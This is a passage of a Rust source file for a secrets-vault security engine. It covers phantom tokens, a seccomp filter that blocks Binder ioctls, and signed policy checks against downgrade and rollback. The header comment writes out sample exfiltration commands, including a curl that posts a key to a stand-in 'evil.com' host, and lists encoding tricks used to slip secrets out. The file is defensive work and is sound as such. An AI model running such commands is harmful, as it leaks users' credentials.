//! Zero-Trust Vault Security Engine (V20):
//!
//! 1. **Phantom Token + Ephemeral Local Mediated Proxy** (`PhantomVaultProxy`):
//!    Terminal commands NEVER receive raw Vault secrets in environment variables by default.
//!    Instead, each env secret gets an ephemeral `AC_PHANTOM_<hex>_<VAR>` placeholder.
//!    Scripts forward requests through `http://127.0.0.1:<port>/vault-proxy?target=<https-url>`
//!    (or `X-Vault-Target` / `HTTP_PROXY`), where Rust validates the locked `allowed_origin`,
//!    substitutes the real secret strictly in-memory over TLS (`redirect::Policy::none()`),
//!    and scrubs the upstream response before returning it. Any exfil attempt (`echo $KEY | base64`,
//!    `curl https://evil.com -d "$KEY"`) only sees a worthless ephemeral phantom token!
//!
//! 2. **Multi-Encoding Secret Leak Blocker** (`scan_and_scrub_vault_secrets`):
//!    Detects & blocks raw, Base64 (standard/url/no-pad + newline-terminated `echo | base64`),
//!    Hex, URL percent-encoded, reversed (`rev`), whitespace/separator-split (`sed 's/./& /g'`),
//!    and prefix/suffix substring slices (`cut -c1-12`).
//!
//! 3. **Zero-Trust Policy & Immutable Audit Log**:
//!    Persisted in SQLite KV (`bots.vault.security_policy.v1` and `bots.vault.audit_log.v1`)
//!    with ZERO raw secret values ever written to logs.

use std::collections::{HashMap, HashSet};
use std::io::{Read as _, Write as _};
use std::path::Path;
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

use ac_ported_kirocrew::bot_surpass::scrub_secret_from_text;
use base64::Engine as _;
use chrono::Utc;
use globset::Glob;
use ring::signature::{UnparsedPublicKey, ECDSA_P256_SHA256_ASN1};
use serde::{Deserialize, Serialize};
use serde_json::json;
use sha2::{Digest, Sha256};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio_util::sync::CancellationToken;
use uuid::Uuid;
use zeroize::Zeroizing;

/// Guard knockout helper (Phase B3 / E, Rule 9): active ONLY when compiled with
/// `--features knockout`. In all normal debug and release builds, folds to `false`
/// with zero `AC_KNOCKOUT` symbols or strings emitted into the binary (`RT-28`).
#[cfg(feature = "knockout")]
pub fn is_guard_knocked_out(guard_id: &str) -> bool {
    std::env::var("AC_KNOCKOUT")
        .map(|v| v.trim() == guard_id)
        .unwrap_or(false)
}

#[cfg(not(feature = "knockout"))]
#[inline(always)]
pub fn is_guard_knocked_out(_guard_id: &str) -> bool {
    false
}

/// WS1.1: Marks the current process non-dumpable (`prctl(PR_SET_DUMPABLE, 0)`) on Linux/Android
/// so same-UID child processes (PTY shell) cannot read `/proc/<pid>/mem`, `/proc/<pid>/environ`,
/// or attach via `ptrace` (RT-13a/b).
pub fn set_process_non_dumpable() -> bool {
    if is_guard_knocked_out("same_uid_hardening") {
        return false;
    }
    #[cfg(any(target_os = "android", target_os = "linux"))]
    {
        // SAFETY: prctl(PR_SET_DUMPABLE, 0) is a standard process-attribute syscall with no pointers.
        unsafe { libc::prctl(libc::PR_SET_DUMPABLE, 0, 0, 0, 0) == 0 }
    }
    #[cfg(not(any(target_os = "android", target_os = "linux")))]
    {
        true
    }
}

/// V21.3 H1: Classic BPF instruction layout matching Linux `struct sock_filter`.
#[repr(C)]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ShellSeccompFilterInsn {
    pub code: u16,
    pub jt: u8,
    pub jf: u8,
    pub k: u32,
}

pub const SECCOMP_AUDIT_ARCH_X86_64: u32 = 0xC000_003E;
pub const SECCOMP_AUDIT_ARCH_AARCH64: u32 = 0xC000_00B7;
pub const SECCOMP_SYS_IOCTL_X86_64: u32 = 16;
pub const SECCOMP_SYS_IOCTL_AARCH64: u32 = 29;
pub const SECCOMP_RET_ERRNO_EPERM: u32 = 0x0005_0001;
pub const SECCOMP_RET_ALLOW: u32 = 0x7fff_0000;

/// Builds the 9-instruction seccomp-BPF filter returning `EPERM` on any Binder `ioctl`
/// (`_IOC_TYPE(req) == 'b'`, i.e. `(req & 0x0000_FF00) == 0x0000_6200`) or wrong arch.
pub const fn binder_blocking_seccomp_program(
    expected_arch: u32,
    sys_ioctl: u32,
) -> [ShellSeccompFilterInsn; 9] {
    const BPF_LD_W_ABS: u16 = 0x20;
    const BPF_JMP_JEQ_K: u16 = 0x15;
    const BPF_ALU_AND_K: u16 = 0x54;
    const BPF_RET_K: u16 = 0x06;
    [
        ShellSeccompFilterInsn { code: BPF_LD_W_ABS, jt: 0, jf: 0, k: 4 },
        ShellSeccompFilterInsn { code: BPF_JMP_JEQ_K, jt: 0, jf: 5, k: expected_arch },
        ShellSeccompFilterInsn { code: BPF_LD_W_ABS, jt: 0, jf: 0, k: 0 },
        ShellSeccompFilterInsn { code: BPF_JMP_JEQ_K, jt: 0, jf: 4, k: sys_ioctl },
        ShellSeccompFilterInsn { code: BPF_LD_W_ABS, jt: 0, jf: 0, k: 24 },
        ShellSeccompFilterInsn { code: BPF_ALU_AND_K, jt: 0, jf: 0, k: 0x0000_FF00 },
        ShellSeccompFilterInsn { code: BPF_JMP_JEQ_K, jt: 0, jf: 1, k: 0x0000_6200 },
        ShellSeccompFilterInsn { code: BPF_RET_K, jt: 0, jf: 0, k: SECCOMP_RET_ERRNO_EPERM },
        ShellSeccompFilterInsn { code: BPF_RET_K, jt: 0, jf: 0, k: SECCOMP_RET_ALLOW },
    ]
}

/// Pure-Rust little-endian cBPF evaluator for `binder_blocking_seccomp_program` (unit-testable on any host OS).
pub fn eval_seccomp_bpf(
    prog: &[ShellSeccompFilterInsn],
    arch: u32,
    nr: u32,
    arg1: u64,
) -> u32 {
    let mut data = [0u8; 64];
    data[0..4].copy_from_slice(&nr.to_le_bytes());
    data[4..8].copy_from_slice(&arch.to_le_bytes());
    data[24..32].copy_from_slice(&arg1.to_le_bytes());
    let mut acc: u32 = 0;
    let mut pc: usize = 0;
    while pc < prog.len() {
        let insn = prog[pc];
        match insn.code {
            0x20 => {
                let off = insn.k as usize;
                acc = u32::from_le_bytes([data[off], data[off + 1], data[off + 2], data[off + 3]]);
                pc += 1;
            }
            0x54 => {
                acc &= insn.k;
                pc += 1;
            }
            0x15 => {
                pc += 1 + if acc == insn.k { insn.jt as usize } else { insn.jf as usize };
            }
            0x06 => return insn.k,
            _ => return SECCOMP_RET_ERRNO_EPERM,
        }
    }
    SECCOMP_RET_ERRNO_EPERM
}

/// V21.3 H1: Async-signal-safe installer called strictly from `Command::pre_exec` inside
/// spawned shell children (NEVER from `CoreDaemon::new` or the UI process).
#[cfg(any(target_os = "android", target_os = "linux"))]
pub unsafe fn install_shell_binder_seccomp_filter() -> std::io::Result<()> {
    #[repr(C)]
    struct SockFprog {
        len: u16,
        filter: *const ShellSeccompFilterInsn,
    }
    const PR_SET_SECCOMP: libc::c_int = 22;
    const PR_SET_NO_NEW_PRIVS: libc::c_int = 38;
    const SECCOMP_MODE_FILTER: libc::c_ulong = 2;

    #[cfg(target_arch = "x86_64")]
    let filter = binder_blocking_seccomp_program(SECCOMP_AUDIT_ARCH_X86_64, SECCOMP_SYS_IOCTL_X86_64);
    #[cfg(target_arch = "aarch64")]
    let filter = binder_blocking_seccomp_program(SECCOMP_AUDIT_ARCH_AARCH64, SECCOMP_SYS_IOCTL_AARCH64);
    #[cfg(not(any(target_arch = "x86_64", target_arch = "aarch64")))]
    return Err(std::io::Error::new(
        std::io::ErrorKind::Unsupported,
        "unsupported architecture for shell seccomp filter",
    ));

    #[cfg(any(target_arch = "x86_64", target_arch = "aarch64"))]
    {
        if libc::prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0 {
            return Err(std::io::Error::last_os_error());
        }
        let prog = SockFprog {
            len: filter.len() as u16,
            filter: filter.as_ptr(),
        };
        if libc::prctl(
            PR_SET_SECCOMP,
            SECCOMP_MODE_FILTER,
            &prog as *const SockFprog as libc::c_ulong,
            0,
            0,
        ) != 0
        {
            return Err(std::io::Error::last_os_error());
        }
        Ok(())
    }
}

#[cfg(test)]
#[test]
fn shell_binder_seccomp_bpf() {
    for (arch, sys_ioctl, wrong_arch) in [
        (SECCOMP_AUDIT_ARCH_X86_64, SECCOMP_SYS_IOCTL_X86_64, 0x4000_0003u32), // AUDIT_ARCH_I386
        (SECCOMP_AUDIT_ARCH_AARCH64, SECCOMP_SYS_IOCTL_AARCH64, 0x4000_0028u32), // AUDIT_ARCH_ARM
    ] {
        let prog = binder_blocking_seccomp_program(arch, sys_ioctl);
        // Binder ioctls -> EPERM (including sign-extended 64-bit request values)
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0xC030_6201), SECCOMP_RET_ERRNO_EPERM); // BINDER_WRITE_READ
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0xFFFF_FFFF_C030_6201), SECCOMP_RET_ERRNO_EPERM);
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0x4004_6207), SECCOMP_RET_ERRNO_EPERM); // BINDER_SET_CONTEXT_MGR
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0xC004_6209), SECCOMP_RET_ERRNO_EPERM); // BINDER_VERSION
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0x4004_6205), SECCOMP_RET_ERRNO_EPERM); // BINDER_SET_MAX_THREADS
        // Non-Binder ioctls -> ALLOW
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0x540E), SECCOMP_RET_ALLOW); // TIOCSCTTY
        assert_eq!(eval_seccomp_bpf(&prog, arch, sys_ioctl, 0x5413), SECCOMP_RET_ALLOW); // TIOCGWINSZ
        // Non-ioctl syscalls -> ALLOW (e.g. read, write, openat, socket(AF_UNIX))
        assert_eq!(eval_seccomp_bpf(&prog, arch, 0, 0), SECCOMP_RET_ALLOW);
        assert_eq!(eval_seccomp_bpf(&prog, arch, 41, 1), SECCOMP_RET_ALLOW); // socket(AF_UNIX)
        assert_eq!(eval_seccomp_bpf(&prog, arch, 257, 0), SECCOMP_RET_ALLOW); // openat
        // Mismatched / 32-bit compat architecture -> EPERM (fail-closed)
        assert_eq!(eval_seccomp_bpf(&prog, wrong_arch, sys_ioctl, 0x5413), SECCOMP_RET_ERRNO_EPERM);
        assert_eq!(eval_seccomp_bpf(&prog, wrong_arch, 0, 0), SECCOMP_RET_ERRNO_EPERM);
    }
}

pub const KV_VAULT_SECURITY_POLICY: &str = "bots.vault.security_policy.v1";
pub const KV_VAULT_POLICY_LAST_SEQ: &str = "bots.vault.security_policy.last_seq.v21";
pub const KV_VAULT_AUDIT_LOG: &str = "bots.vault.audit_log.v1";
pub const KV_VAULT_SECURITY_AUDIT: &str = "bots.vault.security_audit_tier.v21";
pub const KV_VAULT_ITEM_MAC_PREFIX: &str = "bots.vault.item_mac.v21_1.";
pub const KV_VAULT_RAW_GRANTS: &str = "bots.vault.raw_grants.v21_1";
pub const KV_VAULT_TAINT_EPOCH: &str = "bots.vault.taint_epoch.v21_1";
pub const KV_VAULT_BOOT_COUNT: &str = "bots.vault.boot_count.v21_2";
pub const KV_VAULT_AUTH_PUBKEY_FINGERPRINT: &str = "bots.vault.auth_pubkey_fp.v21_2";
pub const KV_VAULT_AUDIT_CHECKPOINT: &str = "bots.vault.audit_checkpoint.v21_2";
pub const VAULT_RUNTIME_ANCHOR_FILE: &str = "vault_runtime_anchor.v21_1.json";
pub const VAULT_STATE_SCHEMA_VERSION: u32 = 1;
pub const AUDIT_ACTION_POLICY_INTEGRITY_FAILED: &str = "policy_integrity_failed";
pub const AUDIT_ACTION_POLICY_CHANGE_DENIED: &str = "policy_change_denied";
pub const AUDIT_ACTION_RAISE_KEY_WEAKENING_DENIED: &str = "raise_key_weakening_denied";
pub const AUDIT_ACTION_STATE_INTEGRITY_FAILED: &str = "state_integrity_failed";
pub const VAULT_INTEGRITY_HMAC_KEY_REF: &str = "__ac_v21_vault_integrity_hmac_key";
pub const VAULT_NATIVE_AUTH_SECRET_REF: &str = "__ac_v21_native_policy_auth_secret";
pub const VAULT_POLICY_SCHEMA_VERSION: u32 = 2;
pub const CURRENT_APP_VERSION_CODE: u32 = 1;
pub const MAX_UNSAFE_RAW_MODE_MINUTES: i64 = 60;
const MAX_VAULT_AUDIT_ENTRIES: usize = 150;

/// Pure RFC 2104 HMAC-SHA256 using `sha2::Sha256` (zero extra crates).
pub fn hmac_sha256_bytes(key: &[u8], data: &[u8]) -> [u8; 32] {
    const BLOCK_SIZE: usize = 64;
    let mut k_block = [0u8; BLOCK_SIZE];
    if key.len() > BLOCK_SIZE {
        let hashed = Sha256::digest(key);
        k_block[..32].copy_from_slice(&hashed);
    } else {
        k_block[..key.len()].copy_from_slice(key);
    }
    let mut ipad = [0x36u8; BLOCK_SIZE];
    let mut opad = [0x5cu8; BLOCK_SIZE];
    for i in 0..BLOCK_SIZE {
        ipad[i] ^= k_block[i];
        opad[i] ^= k_block[i];
    }
    let mut inner = Sha256::new();
    inner.update(ipad);
    inner.update(data);
    let inner_digest = inner.finalize();

    let mut outer = Sha256::new();
    outer.update(opad);
    outer.update(inner_digest);
    let out = outer.finalize();
    let mut arr = [0u8; 32];
    arr.copy_from_slice(&out);
    arr
}

pub fn hmac_sha256_hex(key: &[u8], data: &[u8]) -> String {
    hex::encode(hmac_sha256_bytes(key, data))
}

pub fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn default_true() -> bool {
    true
}

fn default_schema_version() -> u32 {
    VAULT_POLICY_SCHEMA_VERSION
}

fn default_min_app_version_code() -> u32 {
    CURRENT_APP_VERSION_CODE
}

fn default_vision_during_fill() -> String {
    "blocked".to_string()
}

fn default_signer_tier() -> String {
    "default".to_string()
}

fn default_integrity_status() -> String {
    "ok".to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct VaultSecurityPolicy {
    #[serde(default = "default_schema_version")]
    pub schema_version: u32,
    #[serde(default = "default_min_app_version_code")]
    pub min_app_version_code: u32,
    #[serde(default)]
    pub seq: u64,
    #[serde(default)]
    pub updated_at_ms: i64,
    #[serde(default = "default_true")]
    pub phantom_terminal_tokens: bool,
    #[serde(default = "default_true")]
    pub multi_encoding_leak_blocker: bool,
    #[serde(default = "default_true")]
    pub taint_guard_vault: bool,
    #[serde(default = "default_true")]
    pub zero_pii_contacts: bool,
    #[serde(default = "default_true")]
    pub biometric_required_sensitive: bool,
    #[serde(default = "default_true")]
    pub mask_sensitive_browser_dom: bool,
    #[serde(default = "default_vision_during_fill")]
    pub vision_during_fill: String,
    #[serde(default = "default_true")]
    pub autofill_origin_binding: bool,
    #[serde(default)]
    pub strict_egress: bool,
    /// Time-boxed per-item Unsafe Raw Mode expiry (UTC epoch ms; 0 = inactive).
    #[serde(default)]
    pub unsafe_raw_mode_until_ms: i64,
    #[serde(default)]
    pub unsafe_raw_mode_item_id: String,
    /// FX5: Binary-scoped Temp Raw Access — real secret is injected ONLY into invocations of
    /// this exact binary verified by canonical path + SHA-256 digest (NEVER into interactive shells!).
    #[serde(default)]
    pub unsafe_raw_mode_binary_path: String,
    #[serde(default)]
    pub unsafe_raw_mode_binary_sha256: String,
    #[serde(default)]
    pub unsafe_raw_mode_allowed_hosts: Vec<String>,
    #[serde(default = "default_signer_tier")]
    pub signer_tier: String,
    #[serde(default)]
    pub ecdsa_signature_b64: String,
    #[serde(default)]
    pub ecdsa_auth_nonce: String,
    #[serde(default)]
    pub ecdsa_auth_patch: String,
    #[serde(default)]
    pub policy_mac_hex: String,
    #[serde(default = "default_integrity_status")]
    pub integrity_status: String,
}

impl Default for VaultSecurityPolicy {
    fn default() -> Self {
        Self {
            schema_version: VAULT_POLICY_SCHEMA_VERSION,
            min_app_version_code: CURRENT_APP_VERSION_CODE,
            seq: 0,
            updated_at_ms: 0,
            phantom_terminal_tokens: true,
            multi_encoding_leak_blocker: true,
            taint_guard_vault: true,
            zero_pii_contacts: true,
            biometric_required_sensitive: true,
            mask_sensitive_browser_dom: true,
            vision_during_fill: "blocked".to_string(),
            autofill_origin_binding: true,
            strict_egress: false,
            unsafe_raw_mode_until_ms: 0,
            unsafe_raw_mode_item_id: String::new(),
            unsafe_raw_mode_binary_path: String::new(),
            unsafe_raw_mode_binary_sha256: String::new(),
            unsafe_raw_mode_allowed_hosts: Vec::new(),
            signer_tier: "default".to_string(),
            ecdsa_signature_b64: String::new(),
            ecdsa_auth_nonce: String::new(),
            ecdsa_auth_patch: String::new(),
            policy_mac_hex: String::new(),
            integrity_status: "ok".to_string(),
        }
    }
}

/// FX3: In-memory ECDSA P-256 verification public keys pushed exclusively via JNI
/// from AndroidKeyStore certificates on every launch (NEVER read from disk/DB/prefs/env!).
#[derive(Debug, Clone, Default)]
pub struct VaultPolicyPublicKeys {
    pub auth_pubkey_uncompressed: Option<[u8; 65]>,
    pub raise_pubkey_uncompressed: Option<[u8; 65]>,
    pub auth_key_per_use_enforced: bool,
}

/// FX3: Verifies a DER/ASN.1 `SHA256withECDSA` signature (as produced by AndroidKeyStore)
/// using `ring::signature::ECDSA_P256_SHA256_ASN1` against a 65-byte uncompressed P-256 point (`0x04 || X || Y`).
pub fn verify_ecdsa_p256_asn1(
    pubkey_65: &[u8; 65],
    message: &[u8],
    sig_b64: &str,
) -> Result<(), String> {
    if pubkey_65[0] != 0x04 {
        return Err("Invalid EC P-256 uncompressed public key prefix (expected 0x04)".into());
    }
    let trimmed = sig_b64.trim();
    if trimmed.is_empty() {
        return Err("Missing ECDSA P-256 policy signature".into());
    }
    let sig_bytes = base64::engine::general_purpose::STANDARD
        .decode(trimmed)
        .map_err(|_| "Invalid base64 encoding in ECDSA P-256 signature".to_string())?;
    if sig_bytes.len() < 8 || sig_bytes.len() > 100 {
        return Err("Malformed ASN.1 DER ECDSA P-256 signature length".into());
    }
    let pk = UnparsedPublicKey::new(&ECDSA_P256_SHA256_ASN1, pubkey_65);
    pk.verify(message, &sig_bytes)
        .map_err(|_| "ECDSA P-256 ASN.1 signature verification failed".to_string())
}

/// FX3: Explicit allowlist of permitted JSON keys in `set_vault_security_policy` requests.
/// Unknown fields MUST be rejected fail-closed!
pub const KNOWN_POLICY_PARAM_KEYS: &[&str] = &[
    "phantomTerminalTokens",
    "multiEncodingLeakBlocker",
    "taintGuardVault",
    "zeroPiiContacts",
    "biometricRequiredSensitive",
    "maskSensitiveBrowserDom",
    "visionDuringFill",
    "autofillOriginBinding",
    "strictEgress",
    "unsafeRawModeUntilMs",
    "unsafeRawModeMinutes",
    "unsafeRawModeItemId",
    "unsafeRawModeBinaryPath",
    "unsafeRawModeBinarySha256",
    "unsafeRawModeAllowedHosts",
    "nativeAuthNonce",
    "nativeAuthProofHex",
    "ecdsaSignatureB64",
    "signerTier",
];

pub fn validate_known_policy_param_fields(param: &serde_json::Value) -> Result<(), String> {
    let Some(obj) = param.as_object() else {
        return Err("Policy update payload must be a JSON object".into());
    };
    for key in obj.keys() {
        if !KNOWN_POLICY_PARAM_KEYS.contains(&key.as_str()) {
            return Err(format!("unknown_policy_field: unrecognized field '{key}' rejected"));
        }
    }
    Ok(())
}

/// FX3: Per-field security partial-order classification for `raise`-tier policy enforcement.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PolicyFieldOrder {
    Unchanged,
    StrictRaise,
    Weakening,
}

/// Evaluates EVERY security field transition between `current` and `next` according to the
/// explicit FX3 per-field ordering table.
pub fn evaluate_policy_field_ordering(
    current: &VaultSecurityPolicy,
    next: &VaultSecurityPolicy,
    now_ms: i64,
) -> Vec<(&'static str, PolicyFieldOrder)> {
    let cmp_bool = |cur: bool, nxt: bool| -> PolicyFieldOrder {
        match (cur, nxt) {
            (false, true) => PolicyFieldOrder::StrictRaise,
            (true, false) => PolicyFieldOrder::Weakening,
            _ => PolicyFieldOrder::Unchanged,
        }
    };
    let cmp_vision = |cur: &str, nxt: &str| -> PolicyFieldOrder {
        let cur_rank: u8 = if cur == "blocked" { 2 } else { 0 };
        let nxt_rank: u8 = if nxt == "blocked" { 2 } else { 0 };
        if nxt_rank > cur_rank {
            PolicyFieldOrder::StrictRaise
        } else if nxt_rank < cur_rank {
            PolicyFieldOrder::Weakening
        } else {
            PolicyFieldOrder::Unchanged
        }
    };
    let cmp_raw_until = |cur_until: i64, nxt_until: i64, cur_item: &str, nxt_item: &str| -> PolicyFieldOrder {
        let cur_active = cur_until > now_ms;
        let nxt_active = nxt_until > now_ms;
        if !cur_active && !nxt_active {
            PolicyFieldOrder::Unchanged
        } else if cur_active && !nxt_active {
            PolicyFieldOrder::StrictRaise
        } else if !cur_active && nxt_active {
            PolicyFieldOrder::Weakening
        } else if nxt_until > cur_until || nxt_item != cur_item {
            PolicyFieldOrder::Weakening
        } else if nxt_until < cur_until {
            PolicyFieldOrder::StrictRaise
        } else {
            PolicyFieldOrder::Unchanged
        }
    };
    let cmp_u32_ge = |cur: u32, nxt: u32| -> PolicyFieldOrder {
        if nxt > cur {
            PolicyFieldOrder::StrictRaise
        } else if nxt < cur {
            PolicyFieldOrder::Weakening
        } else {
            PolicyFieldOrder::Unchanged
        }
    };
    let cmp_seq_inc = |cur: u64, nxt: u64| -> PolicyFieldOrder {
        if nxt > cur {
            PolicyFieldOrder::StrictRaise
        } else if nxt < cur {
            PolicyFieldOrder::Weakening
        } else {
            PolicyFieldOrder::Unchanged
        }
    };

    vec![
        ("schema_version", cmp_u32_ge(current.schema_version, next.schema_version)),
        ("min_app_version_code", cmp_u32_ge(current.min_app_version_code, next.min_app_version_code)),
        ("seq", cmp_seq_inc(current.seq, next.seq)),
        ("phantom_terminal_tokens", cmp_bool(current.phantom_terminal_tokens, next.phantom_terminal_tokens)),
        ("multi_encoding_leak_blocker", cmp_bool(current.multi_encoding_leak_blocker, next.multi_encoding_leak_blocker)),
        ("taint_guard_vault", cmp_bool(current.taint_guard_vault, next.taint_guard_vault)),
        ("zero_pii_contacts", cmp_bool(current.zero_pii_contacts, next.zero_pii_contacts)),
        ("biometric_required_sensitive", cmp_bool(current.biometric_required_sensitive, next.biometric_required_sensitive)),
        ("mask_sensitive_browser_dom", cmp_bool(current.mask_sensitive_browser_dom, next.mask_sensitive_browser_dom)),
        ("vision_during_fill", cmp_vision(&current.vision_during_fill, &next.vision_during_fill)),
        ("autofill_origin_binding", cmp_bool(current.autofill_origin_binding, next.autofill_origin_binding)),
        ("strict_egress", cmp_bool(current.strict_egress, next.strict_egress)),
        (
            "unsafe_raw_mode_until_ms",
            cmp_raw_until(
                current.unsafe_raw_mode_until_ms,
                next.unsafe_raw_mode_until_ms,
                &current.unsafe_raw_mode_item_id,
                &next.unsafe_raw_mode_item_id,
            ),
        ),
    ]
}

/// FX3: Enforces that a `raise`-tier policy transition is NOT weaker than `current` in ANY field.
pub fn verify_raise_tier_non_weakening(
    current: &VaultSecurityPolicy,
    next: &VaultSecurityPolicy,
    now_ms: i64,
    require_strict_seq_inc: bool,
) -> Result<(), String> {
    if is_guard_knocked_out("ecdsa_raise_tier_ordering") {
        return Ok(());
    }
    if require_strict_seq_inc && next.seq <= current.seq {
        return Err(format!(
            "raise_key_weakening_denied: seq must strictly increase (got {}, current {})",
            next.seq, current.seq
        ));
    }
    for (field, ord) in evaluate_policy_field_ordering(current, next, now_ms) {
        if ord == PolicyFieldOrder::Weakening {
            return Err(format!(
                "raise_key_weakening_denied: raise-tier key cannot weaken field '{field}'"
            ));
        }
    }
    Ok(())
}

impl VaultSecurityPolicy {
    pub fn canonical_signing_payload(&self) -> String {
        let tier_norm = match self.signer_tier.trim() {
            "auth" | "auth_key" => "auth",
            "raise" | "raise_key" => "raise",
            "default" | "" => "default",
            other => other,
        };
        format!(
            "v={};minApp={};seq={};ts={};phantom={};multiEnc={};taint={};zeroPii={};bio={};domMask={};vision={};originBind={};egress={};rawUntil={};rawItem={};rawBin={};rawSha={};rawHosts={};tier={}",
            self.schema_version,
            self.min_app_version_code,
            self.seq,
            self.updated_at_ms,
            self.phantom_terminal_tokens,
            self.multi_encoding_leak_blocker,
            self.taint_guard_vault,
            self.zero_pii_contacts,
            self.biometric_required_sensitive,
            self.mask_sensitive_browser_dom,
            self.vision_during_fill,
            self.autofill_origin_binding,
            self.strict_egress,
            self.unsafe_raw_mode_until_ms,
            self.unsafe_raw_mode_item_id,
            self.unsafe_raw_mode_binary_path,
            self.unsafe_raw_mode_binary_sha256,
            self.unsafe_raw_mode_allowed_hosts.join(","),
            tier_norm,
        )
    }

    pub fn canonical_signing_bytes(&self) -> Vec<u8> {
        self.canonical_signing_payload().into_bytes()
    }

    pub fn has_any_lowered_guard(&self, now_ms: i64) -> bool {
        !self.phantom_terminal_tokens
            || !self.multi_encoding_leak_blocker
            || !self.taint_guard_vault
            || !self.zero_pii_contacts
            || !self.biometric_required_sensitive
            || !self.mask_sensitive_browser_dom
            || !self.autofill_origin_binding
            || self.vision_during_fill != "blocked"
            || self.unsafe_raw_mode_until_ms > now_ms
    }

    pub fn compute_mac(&self, integrity_key: &[u8]) -> String {
        hmac_sha256_hex(integrity_key, self.canonical_signing_payload().as_bytes())
    }

    pub fn sign_with_key(&mut self, integrity_key: &[u8]) {
        self.integrity_status = "ok".to_string();
        self.policy_mac_hex = self.compute_mac(integrity_key);
    }

    /// Returns true if `self` weakens ANY security guard compared to `current`.
    pub fn is_lowering_compared_to(&self, current: &VaultSecurityPolicy, now_ms: i64) -> bool {
        evaluate_policy_field_ordering(current, self, now_ms)
            .into_iter()
            .any(|(f, o)| f != "seq" && o == PolicyFieldOrder::Weakening)
    }

    /// Returns true if time-boxed Unsafe Raw Mode is currently active for `item_id`.
    pub fn is_unsafe_raw_mode_active_for(&self, item_id: &str, now_ms: i64) -> bool {
        if self.unsafe_raw_mode_until_ms <= now_ms {
            return false;
        }
        if self.unsafe_raw_mode_item_id.is_empty() {
            return false;
        }
        self.unsafe_raw_mode_item_id == item_id
    }

    /// Verifies MAC integrity, monotonic `seq`, `min_app_version_code`, and `raise`-tier non-weakening.
    pub fn verify_integrity(
        &self,
        integrity_key: Option<&[u8]>,
        last_known_seq: u64,
        running_app_version_code: u32,
    ) -> Result<(), String> {
        let now_ms = Utc::now().timestamp_millis();
        if self.schema_version < VAULT_POLICY_SCHEMA_VERSION {
            return Err(format!(
                "Policy schema downgrade refused (got v{}, min v{})",
                self.schema_version, VAULT_POLICY_SCHEMA_VERSION
            ));
        }
        if self.min_app_version_code > running_app_version_code {
            return Err(format!(
                "APK downgrade refused (policy requires versionCode >= {}, running {})",
                self.min_app_version_code, running_app_version_code
            ));
        }
        if self.seq < last_known_seq {
            return Err(format!(
                "Policy rollback detected (seq {} < last verified seq {})",
                self.seq, last_known_seq
            ));
        }
        let tier = self.signer_tier.trim();
        if !matches!(tier, "default" | "auth" | "auth_key" | "raise" | "raise_key") {
            return Err(format!("Unknown policy signerTier '{tier}' rejected"));
        }
        if matches!(tier, "raise" | "raise_key") {
            let baseline = VaultSecurityPolicy::default();
            verify_raise_tier_non_weakening(&baseline, self, now_ms, false)?;
        }
        if let Some(key) = integrity_key {
            if key.len() < 16 {
                return Err("Vault integrity HMAC key unavailable (fail-closed)".into());
            }
            if self.policy_mac_hex.is_empty() {
                return Err("Policy missing integrity MAC signature".into());
            }
            let expected = self.compute_mac(key);
            if !constant_time_eq(expected.as_bytes(), self.policy_mac_hex.as_bytes()) {
                return Err("Policy integrity MAC verification failed (possible tampering)".into());
            }
        }
        Ok(())
    }

    /// FX3: Full cryptographic verification combining MAC + JNI-pinned AndroidKeyStore ECDSA P-256
    /// public keys + tier ordering enforcement. HMAC alone is NEVER sufficient for `auth`-tier or
    /// lowered policies!
    pub fn verify_integrity_with_pubkeys(
        &self,
        integrity_key: Option<&[u8]>,
        pubkeys: &VaultPolicyPublicKeys,
        current_baseline: &VaultSecurityPolicy,
        last_known_seq: u64,
        running_app_version_code: u32,
    ) -> Result<(), String> {
        self.verify_integrity(integrity_key, last_known_seq, running_app_version_code)?;
        let now_ms = Utc::now().timestamp_millis();
        let tier = self.signer_tier.trim();
        let payload = self.canonical_signing_bytes();

        match tier {
            "auth" | "auth_key" => {
                let auth_pub = pubkeys.auth_pubkey_uncompressed.as_ref().ok_or_else(|| {
                    "ECDSA auth-tier verification key not injected via JNI (HMAC alone insufficient)"
                        .to_string()
                })?;
                if !pubkeys.auth_key_per_use_enforced {
                    return Err(
                        "ECDSA auth-tier key does not enforce per-use user authentication".into(),
                    );
                }
                let direct_ok =
                    verify_ecdsa_p256_asn1(auth_pub, &payload, &self.ecdsa_signature_b64).is_ok();
                if !direct_ok {
                    if self.ecdsa_auth_nonce.trim().is_empty()
                        || self.ecdsa_auth_patch.trim().is_empty()
                    {
                        return Err(
                            "ECDSA P-256 ASN.1 signature verification failed for auth-tier policy"
                                .into(),
                        );
                    }
                    let patch_msg = format!(
                        "{}:{}",
                        self.ecdsa_auth_nonce.trim(),
                        self.ecdsa_auth_patch.trim()
                    );
                    verify_ecdsa_p256_asn1(
                        auth_pub,
                        patch_msg.as_bytes(),
                        &self.ecdsa_signature_b64,
                    )?;
                    verify_policy_matches_signed_auth_patch(self, &self.ecdsa_auth_patch, now_ms)?;
                }
            }
            "raise" | "raise_key" => {
                verify_raise_tier_non_weakening(current_baseline, self, now_ms, false)?;
                if let Some(raise_pub) = pubkeys.raise_pubkey_uncompressed.as_ref() {
                    verify_ecdsa_p256_asn1(raise_pub, &payload, &self.ecdsa_signature_b64)?;
                } else if !self.ecdsa_signature_b64.trim().is_empty() {
                    return Err(
                        "Policy carries ECDSA signature but raise verification key is unavailable"
                            .into(),
                    );
                }
            }
            "default" => {
                if self.has_any_lowered_guard(now_ms) {
                    return Err("Default-tier policy cannot contain lowered guards".into());
                }
            }
